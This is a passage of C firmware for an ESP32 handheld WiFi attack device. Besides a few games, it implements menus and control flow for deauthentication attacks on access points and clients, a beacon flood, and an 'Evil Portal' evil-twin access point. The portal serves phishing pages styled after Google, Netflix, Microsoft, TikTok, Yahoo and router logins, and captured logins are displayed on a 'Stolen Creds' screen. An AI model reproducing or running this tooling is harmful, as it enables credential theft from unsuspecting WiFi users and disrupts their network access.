                if(apy<PTOP+1) apy=PTOP+1;
                if(apy>PBOT-PPAD-1) apy=PBOT-PPAD-1;
                if(bvx>0 && bx>=118 && by>=apy && by<=apy+PPAD){
                    bvx=-(2+(ascore/3)); bvy+=((by-(apy+PPAD/2))>0)?1:-1;
                    if(bvy>3){bvy=3;} if(bvy<-3){bvy=-3;}
                    bx=117;
                }

                /* score */
                if(bx<0){ ascore++; bx=64;by=36;bvx=2;bvy=(esp_random()&1)?1:-1; }
                if(bx>127){ pscore++; bx=64;by=36;bvx=-2;bvy=(esp_random()&1)?1:-1; }
            }

            /* draw */
            char ps[16];snprintf(ps,sizeof(ps),"%d  PONG  %d",pscore,ascore);
            ostr_si(16,0,ps,1,false);
            /* center dashes */
            for(int y=8;y<64;y+=5) opx(63,y,1);
            /* paddles */
            orect(4,ppy,3,PPAD,1);
            orect(121,apy,3,PPAD,1);
            /* ball */
            orect(bx-1,by-1,3,3,1);
            ostr_si(16,52,"OK=quit",1,false);
            break;
        }

        case SCR_GAME_BREAKOUT:{
            /* UP=left DN=right SEL=quit | 5 rows of bricks */
            static int bkpx=52,bkbx=64,bkby=55,bkvx=2,bkvy=-2;
            static uint32_t bklast=0;
            static bool bkinit=false;
            static uint8_t bricks[5][10];
            static int bkscore=0,bklives=3;
            #define BKW 11
            #define BKH 5

            if(!bkinit){
                bkpx=52;bkbx=64;bkby=55;bkvx=2;bkvy=-2;bkscore=0;bklives=3;
                for(int r=0;r<5;r++) for(int c=0;c<10;c++) bricks[r][c]=1;
                bkinit=true;bklast=now;
            }
            if(sel){bkinit=false;scr=SCR_GAMES_MENU;sel_idx=0;sel_anim=0;anim_active=false;break;}
            if(up && bkpx>2) bkpx-=6;
            if(dn && bkpx<104) bkpx+=6;

            if(now-bklast>16){
                bklast=now;
                bkbx+=bkvx; bkby+=bkvy;
                if(bkbx<=1){bkbx=1;bkvx=-bkvx;}
                if(bkbx>=126){bkbx=126;bkvx=-bkvx;}
                if(bkby<=8){bkby=8;bkvy=-bkvy;}
                /* paddle */
                if(bkby>=53&&bkby<=57&&bkbx>=bkpx&&bkbx<=bkpx+24){
                    bkvy=-2; bkvx=((bkbx-(bkpx+12))/4);
                    if(bkvx==0)bkvx=1;
                }
                /* ball lost */
                if(bkby>63){bklives--;bkbx=64;bkby=55;bkvx=2;bkvy=-2;if(bklives<=0)bkinit=false;}
                /* brick collision */
                for(int r=0;r<5;r++){
                    for(int c=0;c<10;c++){
                        if(!bricks[r][c]) continue;
                        int bx2=2+c*13,by2=10+r*6;
                        if(bkbx>=bx2&&bkbx<=bx2+BKW&&bkby>=by2&&bkby<=by2+BKH){
                            bricks[r][c]=0;bkscore++;bkvy=-bkvy;
                        }
                    }
                }
            }

            /* draw */
            char bkbuf[20];snprintf(bkbuf,sizeof(bkbuf),"BRKOUT %d L:%d",bkscore,bklives);
            ostr_si(2,0,bkbuf,1,false);
            for(int r=0;r<5;r++) for(int c=0;c<10;c++){
                if(!bricks[r][c]) continue;
                int bx2=2+c*13,by2=10+r*6;
                orect(bx2,by2,BKW,BKH-1,1);
            }
            orect(bkpx,56,24,3,1);
            orect(bkbx-1,bkby-1,3,3,1);
            if(bklives<=0){
                orect(14,20,100,24,0);
                orect(14,20,100,1,1);orect(14,43,100,1,1);
                orect(14,20,1,24,1);orect(113,20,1,24,1);
                ostr_si(22,25,"GAME OVER",1,false);
                char lb[12];snprintf(lb,sizeof(lb),"Score:%d",bkscore);
                ostr_si(36,34,lb,1,false);
                if(up||dn){bkinit=false;}
            }
            break;
        }

        case SCR_GAME_FLAPPY:{
            /* UP=flap SEL=quit — dodge pipes */
            static int fy=32,fvy=0;
            static int px1=128,pg1=20,px2=180,pg2=28;
            static int fscore=0,fdead=0;
            static uint32_t flast=0;
            static bool finit=false;
            #define FGAP 22
            #define FPIPE 10

            if(!finit){fy=32;fvy=0;px1=128;pg1=14+(esp_random()%28);px2=192;pg2=14+(esp_random()%28);fscore=0;fdead=0;finit=true;flast=now;}
            if(sel){finit=false;scr=SCR_GAMES_MENU;sel_idx=0;sel_anim=0;anim_active=false;break;}

            if(fdead){
                orect(10,18,108,28,0);
                orect(10,18,108,1,1);orect(10,45,108,1,1);
                orect(10,18,1,28,1);orect(117,18,1,28,1);
                ostr_si(20,22,"GAME OVER",1,false);
                char fs[14];snprintf(fs,sizeof(fs),"Score: %d",fscore);
                ostr_si(36,32,fs,1,false);
                ostr_si(16,40,"UP=retry OK=quit",1,false);
                if(up){finit=false;}
                break;
            }

            if(up) fvy=-4;
            if(now-flast>40){
                flast=now;
                fvy+=1; if(fvy>3)fvy=3;
                fy+=fvy;
                px1-=2; px2-=2;
                if(px1<-FPIPE){px1=px2+64;pg1=14+(esp_random()%28);fscore++;}
                if(px2<-FPIPE){px2=px1+64;pg2=14+(esp_random()%28);}
                /* collision */
                if(fy<0||fy>61) fdead=1;
                /* pipe 1 */
                if(px1>0&&px1<16){
                    if(fy<pg1||fy>pg1+FGAP) fdead=1;
                }
                /* pipe 2 */
                if(px2>0&&px2<16){
                    if(fy<pg2||fy>pg2+FGAP) fdead=1;
                }
            }

            /* draw */
            char fbuf[14];snprintf(fbuf,sizeof(fbuf),"FLAPPY %d",fscore);
            ostr_si(30,0,fbuf,1,false);
            /* pipes */
            if(px1>=0&&px1<128){ orect(px1,0,FPIPE,pg1,1); orect(px1,pg1+FGAP,FPIPE,64-(pg1+FGAP),1); }
            if(px2>=0&&px2<128){ orect(px2,0,FPIPE,pg2,1); orect(px2,pg2+FGAP,FPIPE,64-(pg2+FGAP),1); }
            /* bird */
            orect(10,fy,5,4,1);
            opx(14,fy+1,0);
            break;
        }

        case SCR_TOOLS_MENU:
            draw_list(tools_items,TOOLS_N,"Scan Tools");
            if(up){ if(sel_idx>0) sel_idx--; else { scr=SCR_WIFI_MENU; sel_idx=0; sel_anim=0; anim_active=false; } }
            if(dn && sel_idx<TOOLS_N-1) sel_idx++;
            if(sel){
                if(sel_idx==0){
                    pending_action=1;
                    job_req=JOB_SCAN; job_done=false;
                    scr=SCR_SCAN;
                } else if(sel_idx==1){
                    atk_ap=0;
                    job_req=JOB_ADV_SCAN; job_done=false;
                    scr=SCR_TOOLS_ADV_SCAN;
                }
                sel_idx=0; sel_anim=0; anim_active=false;
            }
            break;

        case SCR_TOOLS_AP_INFO:{
            titlebar("AP Info");
            if(ap_count==0){
                ostr_si(4,24,"No APs found",1,false);
            } else {
                char buf[24];
                snprintf(buf,sizeof(buf),"%.13s",aps[sel_idx].ssid);
                ostr_si(2,10,buf,1,false);
                snprintf(buf,sizeof(buf),"%02X:%02X:%02X:%02X:%02X:%02X",
                    aps[sel_idx].bssid[0],aps[sel_idx].bssid[1],aps[sel_idx].bssid[2],
                    aps[sel_idx].bssid[3],aps[sel_idx].bssid[4],aps[sel_idx].bssid[5]);
                ostr_si(2,20,buf,1,false);
                snprintf(buf,sizeof(buf),"ch%d %ddBm",aps[sel_idx].ch,aps[sel_idx].rssi);
                ostr_si(2,30,buf,1,false);
                wifi_auth_mode_t auth=aps[sel_idx].authmode;
                if(auth==WIFI_AUTH_WPA3_PSK) ostr_si(2,40,"WPA3 PROTECTED",1,false);
                else if(auth==WIFI_AUTH_WPA2_PSK) ostr_si(2,40,"WPA2 DEAUTHABLE",1,false);
                else if(auth==WIFI_AUTH_OPEN) ostr_si(2,40,"OPEN DEAUTHABLE",1,false);
                else ostr_si(2,40,"MIXED",1,false);
                ostr_si(2,52,"UP/DN browse",1,false);
            }
            if(up && sel_idx>0) sel_idx--;
            if(dn && sel_idx<ap_count-1) sel_idx++;
            if(sel){ scr=SCR_TOOLS_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }

        case SCR_TOOLS_ADV_SCAN:{
            titlebar("Adv Scan");
            char buf[24];
            if(ap_count>0) snprintf(buf,sizeof(buf),"AP:%.11s",aps[atk_ap].ssid);
            else snprintf(buf,sizeof(buf),"scanning...");
            ostr_si(0,10,buf,1,false);
            if(!job_done){
                ostr_si(0,22,"Sniffing 3s...",1,false);
            } else {
                snprintf(buf,sizeof(buf),"%d client(s)",client_count);
                ostr_si(0,22,buf,1,false);
                for(int ci=0;ci<client_count&&ci<3;ci++){
                    snprintf(buf,sizeof(buf),"%02X:%02X:%02X %ddBm",
                        clients[ci].mac[3],clients[ci].mac[4],clients[ci].mac[5],clients[ci].rssi);
                    ostr_si(0,32+ci*10,buf,1,false);
                }
                if(client_count==0) ostr_si(0,32,"No clients seen",1,false);
            }
            ostr_si(0,56,"OK=back",1,false);
            if(job_done && sel){ scr=SCR_TOOLS_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }

        case SCR_DEAUTH_MENU:
            draw_list(deauth_items,DEAUTH_N,"Deauth");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=DEAUTH_N-1; }
            if(dn){ if(sel_idx<DEAUTH_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                if(sel_idx==DEAUTH_N-1){ scr=SCR_WIFI_MENU; sel_idx=0; sel_anim=0; anim_active=false; break; }
                pending_deauth=sel_idx;
                job_req=JOB_SCAN; job_done=false; scr=SCR_SCAN;
                sel_idx=0; sel_anim=0; anim_active=false;
            }
            break;

        case SCR_EVIL_MENU:
            draw_list(evil_items,EVIL_N,"Evil Portal");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=EVIL_N-1; }
            if(dn){ if(sel_idx<EVIL_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                pending_evil=sel_idx;
                if(pending_evil==EVIL_N-1){ scr=SCR_WIFI_MENU; sel_idx=0; sel_anim=0; anim_active=false; break; }
                sel_idx=0; sel_anim=0; anim_active=false;
                if(pending_evil==0) scr=SCR_EVIL_SSID;
                else if(pending_evil==1) scr=SCR_EVIL_PAGE;
                else if(pending_evil==2){
                    if(chosen_ssid_idx>=0) snprintf(evil_ssid,sizeof(evil_ssid),"%s",ssid_presets[chosen_ssid_idx]);
                    portal_page_idx=chosen_page_idx;
                    job_req=JOB_START_AP; job_done=false;
                    scr=SCR_EVIL_START;
                }
                else if(pending_evil==3) scr=SCR_EVIL_VIEW;
                else if(pending_evil==4){
                    creds_count=0;
                    scr=SCR_EVIL_RESET;
                }
                else if(pending_evil==5){
                    want_evil_twin=true;
                    job_req=JOB_SCAN; job_done=false;
                    scr=SCR_SCAN;
                }
            }
            break;

        case SCR_EVIL_VIEW: {
            /* Full screen text viewer for credentials */
            titlebar("Stolen Creds");
            
            if(creds_count == 0){
                ostr_si(4, 24, "No creds yet", 1, false);
            } else {
                /* Show the most recent 4 credentials. 
                   Each credential is wrapped to 2 lines of 20 chars. */
                int display_count = (creds_count > 4) ? 4 : creds_count;
                int start_idx = creds_count - display_count;
                
                for(int i=0; i<display_count; i++) {
                    int idx = (start_idx + i) % MAX_CREDS;
                    char line1[22], line2[22];
                    
                    /* Split the raw HTTP body string into two visual lines */
                    snprintf(line1, 22, "%.20s", creds_buf[idx]);
                    int len = strlen(creds_buf[idx]);
                    if(len > 20) {
                        snprintf(line2, 22, "%.20s", creds_buf[idx] + 20);
                    } else {
                        line2[0] = '\0';
                    }
                    
                    int y = 12 + (i * 12);
                    ostr_si(0, y, line1, 1, false);
                    if(line2[0] != '\0') {
                        ostr_si(0, y+6, line2, 1, false);
                    }
                }
            }
            
            /* Allow exiting back to the Evil Menu */
            if(up || dn || sel) { 
                scr=SCR_EVIL_MENU; 
                sel_idx=0; 
                sel_anim=0; 
                anim_active=false; 
            }
            break;
        }

        case SCR_EVIL_RESET:
            titlebar("Reset Creds");
            ostr_si(4,24,"Cleared!",1,false);
            if(sel) { scr=SCR_EVIL_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
            break;

        case SCR_EVIL_SSID:
            draw_list(ssid_presets,N_SSID_PRESETS,"Pick SSID");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=N_SSID_PRESETS-1; }
            if(dn){ if(sel_idx<N_SSID_PRESETS-1) sel_idx++; else sel_idx=0; }
            if(sel){
                if(sel_idx==0){
                    scr=SCR_EVIL_SSID_CUSTOM; sel_idx=0; sel_anim=0; anim_active=false;
                } else {
                    chosen_ssid_idx=sel_idx; scr=SCR_EVIL_MENU; sel_idx=0; sel_anim=0; anim_active=false;
                }
            }
            break;

        case SCR_EVIL_SSID_CUSTOM:{
            /* On-screen keyboard: grid of keys, UP/DN/SEL=move+pick (acts like a cursor via hold-repeat),
               we use UP=prev key, DN=next key, SEL=type the highlighted key.
               Special keys: SPACE, DEL, DONE are part of the grid. */
            static const char *kb_rows[] = {
                "ABCDEFGHIJ",
                "KLMNOPQRST",
                "UVWXYZ0123",
                "456789-_  ",
            };
            #define KB_ROWS 4
            #define KB_COLS 10
            static int kidx=0; /* flattened index 0..39, plus specials beyond */
            #define KB_TOTAL (KB_ROWS*KB_COLS)
            #define KEY_SPACE KB_TOTAL
            #define KEY_DEL   (KB_TOTAL+1)
            #define KEY_DONE  (KB_TOTAL+2)
            #define KEY_MAX   (KB_TOTAL+3)

            int clen=strlen(custom_ssid_buf);
            titlebar("Custom SSID");

            /* current text with cursor block */
            char disp[20];
            snprintf(disp,sizeof(disp),"%.14s_",custom_ssid_buf);
            ostr_si(2,9,disp,1,false);

            /* draw keyboard grid — compact 4 rows, 7px tall each, starting y=18 */
            for(int r=0;r<KB_ROWS;r++){
                for(int c=0;c<KB_COLS;c++){
                    int ki=r*KB_COLS+c;
                    char ch=kb_rows[r][c];
                    if(ch==' ') continue;
                    int x=2+c*12, y=18+r*8;
                    char kb[2]={ch,0};
                    if(ki==kidx) orect(x-1,y-1,9,8,1);
                    ostr_si(x,y,kb,1,(ki==kidx));
                }
            }
            /* special keys row — fits at bottom within 64px */
            int sy=18+KB_ROWS*8+1;
            const char *specials[3]={"SPC","DEL","OK"};
            int sx[3]={2,38,74};
            for(int i=0;i<3;i++){
                int ki=KB_TOTAL+i;
                bool hi=(kidx==ki);
                if(hi) orect(sx[i]-1,sy-1,24,8,1);
                ostr_si(sx[i],sy,specials[i],1,hi);
            }

            /* nav: UP = previous key, DN = next key (wraps), SEL = activate */
            if(up){ kidx--; if(kidx<0) kidx=KEY_MAX-1; }
            if(dn){ kidx++; if(kidx>=KEY_MAX) kidx=0; }

            if(sel){
                if(kidx==KEY_DONE){
                    if(clen>0){
                        snprintf(evil_ssid,sizeof(evil_ssid),"%s",custom_ssid_buf);
                        chosen_ssid_idx=-1;
                        kidx=0;
                        scr=SCR_EVIL_MENU; sel_idx=0; sel_anim=0; anim_active=false;
                    }
                } else if(kidx==KEY_DEL){
                    if(clen>0) custom_ssid_buf[clen-1]=0;
                } else if(kidx==KEY_SPACE){
                    if(clen<14){ custom_ssid_buf[clen]=' '; custom_ssid_buf[clen+1]=0; }
                } else if(kidx<KB_TOTAL){
                    int r=kidx/KB_COLS, c=kidx%KB_COLS;
                    char ch=kb_rows[r][c];
                    if(ch!=' ' && clen<14){ custom_ssid_buf[clen]=ch; custom_ssid_buf[clen+1]=0; }
                }
            }
            break;
        }

        case SCR_EVIL_PAGE:
            draw_list(page_names,N_PAGES,"Pick Page");
            if(up){ if(sel_idx>0) sel_idx--; else { scr=SCR_EVIL_MENU; sel_idx=0; sel_anim=0; anim_active=false; } }
            if(dn && sel_idx<N_PAGES-1) sel_idx++;
            if(sel){ chosen_page_idx=sel_idx; scr=SCR_EVIL_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
            break;

        case SCR_SCAN:{
            static uint32_t last_spin=0;
            static int spin=0;
            if(now - last_spin > 150){
                if(++spin>3) spin=0;
                last_spin=now;
            }
            const char *dots[]={"   "," . "," ..","..."};
            titlebar("Scanning");
            ostr_si(4,24,dots[spin],1,false);
            if(job_done){
                job_done=false;
                if(ap_count>0){
                    if(pending_action==1) scr=SCR_TOOLS_AP_INFO;
                    else scr=SCR_AP_LIST;
                    sel_idx=0; sel_anim=0; anim_active=false;
                } else {
                    if(pending_action>=4) scr=SCR_WIFI_MENU;
                    else scr=SCR_DEAUTH_MENU;
                }
            }
            break;
        }

        case SCR_AP_LIST:
            if(ap_count==0){
                titlebar("No APs");ostr_si(4,24,"none found",1,false);
                if(sel){ scr=SCR_DEAUTH_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
                break;
            }
            /* Use draw_list instead of draw_wheel for small text and no animation */
            draw_list(ap_names,ap_count,"Pick AP");
            
            /* Show channel info at the bottom */
            {
                char info[24];
                snprintf(info,sizeof(info),"ch%d %ddBm %s",aps[sel_idx].ch,aps[sel_idx].rssi, (aps[sel_idx].ch > 14) ? "(5G)" : "");
                ostr_si(2,58,info,1,false);
            }
            
            if(up){ if(sel_idx>0) sel_idx--; else { scr=want_evil_twin ? SCR_EVIL_MENU : (pending_action==4) ? SCR_HOME : SCR_DEAUTH_MENU; sel_idx=0; sel_anim=0; anim_active=false; want_evil_twin=false; } }
            if(dn && sel_idx<ap_count-1) sel_idx++;
            if(sel){
                atk_ap=sel_idx;
                if(want_evil_twin){
                    /* Rogue AP mode */
                    snprintf(evil_ssid,sizeof(evil_ssid),"%s",aps[atk_ap].ssid);
                    portal_page_idx = chosen_page_idx;
                    
                    /* Set the state BEFORE starting to avoid race conditions */
                    atk_sent=0;
                    atk_active=true;
                    atk_mode=ATK_ROGUE_AP;
                    
                    start_rogue_ap(atk_ap);
                    want_evil_twin=false;
                    scr=SCR_ROGUE_RUN;
                }
                else if(pending_action==4){
                    scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false;
                }
                else if(pending_action==0 && pending_deauth==0){
                    atk_sent=0; atk_mode=ATK_DEAUTH_AP; atk_active=true;
                    scr=SCR_DEAUTH_RUN;
                } else if(pending_action==0 && pending_deauth==1){
                    job_req=JOB_SNIFF; job_done=false;
                    scr=SCR_CLIENT_SCAN;
                } else if(pending_action==0 && pending_deauth==2){
                    atk_sent=0; atk_all_idx=0; atk_mode=ATK_DEAUTH_ALL; atk_active=true;
                    scr=SCR_DEAUTH_RUN;
                } else if(pending_action==0 && pending_deauth==3){
                    atk_sent=0; atk_mode=ATK_SA_QUERY; atk_active=true;
                    scr=SCR_DEAUTH_RUN;
                }
                sel_idx=0; sel_anim=0; anim_active=false;
            }
            break;

        case SCR_CLIENT_SCAN:{
            static uint32_t last_spin_c=0;
            static int spin=0;
            if(now - last_spin_c > 150){
                if(++spin>3) spin=0;
                last_spin_c=now;
            }
            const char *dots[]={"   "," . "," ..","..."};
            titlebar("Sniffing...");
            ostr_si(4,24,dots[spin],1,false);
            if(job_done){
                job_done=false;
                if(client_count>0){ scr=SCR_CLIENT_LIST; sel_idx=0; sel_anim=0; anim_active=false; }
                else { scr=SCR_DEAUTH_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
            }
            break;
        }

        case SCR_CLIENT_LIST:
            if(client_count==0){
                titlebar("No clients");ostr_si(4,24,"none",1,false);
                if(sel){ scr=SCR_DEAUTH_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
                break;
            }
            draw_list(client_names,client_count,"Pick client");
            if(up){ if(sel_idx>0) sel_idx--; else { scr=(pending_action==4) ? SCR_HOME : SCR_DEAUTH_MENU; sel_idx=0; sel_anim=0; anim_active=false; } }
            if(dn && sel_idx<client_count-1) sel_idx++;
            if(sel){
                atk_client=sel_idx;
                atk_sent=0; atk_mode=ATK_DEAUTH_CLIENT; atk_active=true;
                scr=SCR_DEAUTH_RUN;
                sel_idx=0; sel_anim=0; anim_active=false;
            }
            break;

        case SCR_DEAUTH_RUN:{
            titlebar("Deauth");
            char buf[24];
            if(atk_mode==ATK_DEAUTH_AP) snprintf(buf,sizeof(buf),"%.18s",aps[atk_ap].ssid);
            else if(atk_mode==ATK_DEAUTH_CLIENT) snprintf(buf,sizeof(buf),"client kick");
            else if(atk_mode==ATK_SA_QUERY) snprintf(buf,sizeof(buf),"Adv Deauth");
            else snprintf(buf,sizeof(buf),"all APs");
            ostr_si(0,12,buf,1,false);
            snprintf(buf,sizeof(buf),"Sent: %lu",(unsigned long)atk_sent);
            ostr_si(0,34,buf,1,false);
            ostr_si(0,52,"OK = exit",1,false);
            if(sel){ atk_active=false; atk_mode=ATK_NONE; scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }

        case SCR_BEACON_RUN:{
            titlebar("Beacon Flood");
            char buf[24];
            snprintf(buf,sizeof(buf),"Sent: %lu",(unsigned long)atk_sent);
            ostr_si(0,14,buf,1,false);
            char fb2[22];snprintf(fb2,sizeof(fb2),"%.20s",funny_base[beacon_idx%N_FUNNY]);
            ostr_si(0,26,fb2,1,false);
            ostr_si(0,52,"OK = exit",1,false);
            if(sel){ atk_active=false; atk_mode=ATK_NONE; scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }

        case SCR_EVIL_START:
            titlebar("Evil Portal");
            ostr_si(4,24,"Starting...",1,false);
            if(job_done){ job_done=false; scr=SCR_EVIL_RUN; }
            break;

        case SCR_ROGUE_RUN: {
            titlebar("Rogue AP");
            char buf[24];
            snprintf(buf,sizeof(buf),"AP:%.12s",evil_ssid);
            ostr_si(0,12,buf,1,false);
            
            snprintf(buf,sizeof(buf),"Deauth: %lu",(unsigned long)atk_sent);
            ostr_si(0,22,buf,1,false);
            
            static uint32_t ui_start = 0;
            if(ui_start == 0) ui_start = xTaskGetTickCount();
            uint32_t ui_elapsed = (xTaskGetTickCount() - ui_start) * portTICK_PERIOD_MS;
            
            if(ui_elapsed < 10000) {
                ostr_si(0,32,"Phase: Kicking",1,false);
            } else {
                ostr_si(0,32,"Phase: Hosting",1,false);
            }
            
            ostr_si(0,52,"OK = exit",1,false);
            
            if(sel){ 
                atk_active=false; 
                atk_mode=ATK_NONE; 
                stop_evil_portal();
                scr=SCR_HOME; 
                sel_idx=0; sel_anim=0; anim_active=false; 
            }
            break;
        }

        case SCR_EVIL_RUN:{
            titlebar("Evil Portal");
            char buf[24];
            snprintf(buf,sizeof(buf),"SSID:%.12s",evil_ssid);
            ostr_si(0,12,buf,1,false);
            snprintf(buf,sizeof(buf),"Page:%.10s",page_names[portal_page_idx]);
            ostr_si(0,22,buf,1,false);
            snprintf(buf,sizeof(buf),"Creds: %d",creds_count);
            ostr_si(0,32,buf,1,false);
            if(creds_count>0){
                char cb[22];snprintf(cb,sizeof(cb),"%.20s",creds_buf[(creds_count-1)%MAX_CREDS]);
                ostr_si(0,42,cb,1,false);
            }
            ostr_si(0,54,"OK = exit",1,false);
            if(sel){ job_req=JOB_STOP_AP; job_done=false; scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }
        }

        bool live=(scr==SCR_DEAUTH_RUN||scr==SCR_BEACON_RUN||scr==SCR_EVIL_RUN||scr==SCR_ROGUE_RUN);
        TickType_t interval = live ? pdMS_TO_TICKS(250) : (any_btn || anim_active) ? pdMS_TO_TICKS(16) : pdMS_TO_TICKS(500);
        if(any_btn || (xTaskGetTickCount()-last_flush)>=interval){
            oled_flush();
            last_flush=xTaskGetTickCount();
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }
}

void app_main(void){
    page_htmls[0]=page_google; page_htmls[1]=page_netflix; page_htmls[2]=page_yahoo;
    page_htmls[3]=page_tiktok; page_htmls[4]=page_microsoft; page_htmls[5]=page_router;
    nvs_flash_init();
    gpio_config_t io={
        .pin_bit_mask=(1ULL<<BTN_UP)|(1ULL<<BTN_DOWN)|(1ULL<<BTN_SEL),
        .mode=GPIO_MODE_INPUT,.pull_up_en=GPIO_PULLUP_ENABLE,
        .pull_down_en=GPIO_PULLDOWN_DISABLE,.intr_type=GPIO_INTR_DISABLE,
    };
    gpio_config(&io);
    oled_init();
    draw_splash();
    oled_clear();
    ostr_si(4,10,"ns-net",2,false);
    ostr_si(4,32,"booting...",1,false);
    oled_flush();
    vTaskDelay(pdMS_TO_TICKS(300));

    page_htmls[0]=page_netflix;
    page_htmls[1]=page_google;
    page_htmls[2]=page_yahoo;
    page_htmls[3]=page_tiktok;
    page_htmls[4]=page_microsoft;
    page_htmls[5]=page_router;

    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_sta();

    wifi_init_config_t wc=WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&wc);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_rx);

    wifi_mtx=xSemaphoreCreateMutex();
    xTaskCreate(attack_task,"atk",6144,NULL,5,NULL);
    xTaskCreate(bg_task,    "bg", 6144,NULL,3,NULL);
    xTaskCreate(ui_task,    "ui", 8192,NULL,4,NULL);
}
